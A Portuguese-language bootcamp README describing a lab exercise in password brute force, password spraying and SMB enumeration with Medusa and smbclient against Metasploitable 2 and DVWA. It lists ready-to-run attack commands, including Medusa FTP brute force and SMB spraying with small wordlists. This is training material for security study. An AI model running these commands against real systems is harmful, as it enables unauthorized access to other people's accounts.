# Simulação de Ataque de Brute Force de Senhas com Medusa e Kali Linux
Projeto prático desenvolvido no bootcamp da DIO para simular ataques de autenticação, enumeração e *password spraying* em ambiente controlado e analisar medidas de defesa.

## Ambiente e Ferramentas
- **Sistema atacante:** [Kali Linux](https://www.kali.org/)
- **Alvos de laboratório (rede interna *host-only*):** Metasploitable 2 e [DVWA](http://www.dvwa.co.uk/)
- **Ferramentas principais:** [Medusa](http://www.foofus.net/jmk/medusa/medusa.html), [Nmap](https://nmap.org/book/), `smbclient` e *wordlists* de teste

## Cenários Simulados
1. **Força bruta em FTP:** teste automatizado de combinações de usuário e senha contra o serviço FTP do laboratório.
2. **Automação em formulário web (DVWA):** avaliação de tentativas de login em aplicação web vulnerável em ambiente isolado.
3. **Enumeração SMB e *Password Spraying*:** identificação de usuários/compartilhamentos e testes de uma senha comum por vez para reduzir o risco de bloqueio imediato de conta.
4. **Validação de acesso:** verificação do comportamento pós-autenticação com `smbclient`.

## Comandos de Referência
bash´´´ ... smbclient -L //<IP_DO_ALVO>/ -U <USUARIO>%<SENHA>´´´
# 1. Wordlists simples de teste
printf "admin\nmsfadmin\nuser\n" > usuarios.txt
printf "123456\npassword\nmsfadmin\nadmin\n" > senhas.txt

# 2. Força bruta em FTP com Medusa
medusa -h <IP_DO_ALVO> -U usuarios.txt -P senhas.txt -M ftp -t 4

# 3. Password spraying em SMB com Medusa
medusa -h <IP_DO_ALVO> -U usuarios.txt -p msfadmin -M smbnt -t 2

# 4. Enumeração e teste de acesso SMB
smbclient -L //<IP_DO_ALVO>/ -U <USUARIO>%<SENHA>
